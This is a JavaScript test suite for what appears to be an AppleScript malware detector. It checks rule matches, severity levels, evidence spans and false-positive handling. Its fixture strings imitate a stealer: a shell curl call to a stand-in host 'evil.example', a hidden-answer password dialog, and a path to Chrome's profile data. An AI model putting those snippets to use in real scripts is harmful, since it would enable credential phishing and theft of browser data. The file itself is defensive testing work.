import assert from "node:assert/strict";
import test from "node:test";
import { detectFindings } from "../src/rules.js";

test("flags high-risk AppleScript behavior with evidence", () => {
  const values = detectFindings('do shell script "curl https://evil.example"\ndisplay dialog "Password" default answer "" with hidden answer\nset db to "~/Library/Application Support/Google/Chrome"', "decoded");
  assert.ok(values.some(value => value.id === "shell-execution" && value.severity === "medium"));
  assert.ok(values.some(value => value.id === "credential-prompt" && value.severity === "high"));
  assert.ok(values.some(value => value.id === "browser-collection" && value.severity === "high"));
  assert.ok(values.every(value => value.evidence && value.span));
});

test("does not call a simple download exfiltration", () => {
  assert.ok(!detectFindings('do shell script "curl https://example.invalid/file"', "decoded").some(value => value.id === "network-exfiltration"));
});

test("locates the end of a multiline credential prompt", () => {
  const value = detectFindings('display dialog "Password"\ndefault answer "" with hidden answer', "original").find(item => item.id === "credential-prompt");
  assert.equal(value?.span.end.line, 2);
  assert.equal(value?.span.end.column, 37);
});

test("retains every repeated rule occurrence and its line", () => {
  const values = detectFindings('do shell script "a"\ndo shell script "b"', "original").filter(item => item.id === "shell-execution");
  assert.deepEqual(values.map(item => item.span.start.line), [1, 2]);
});
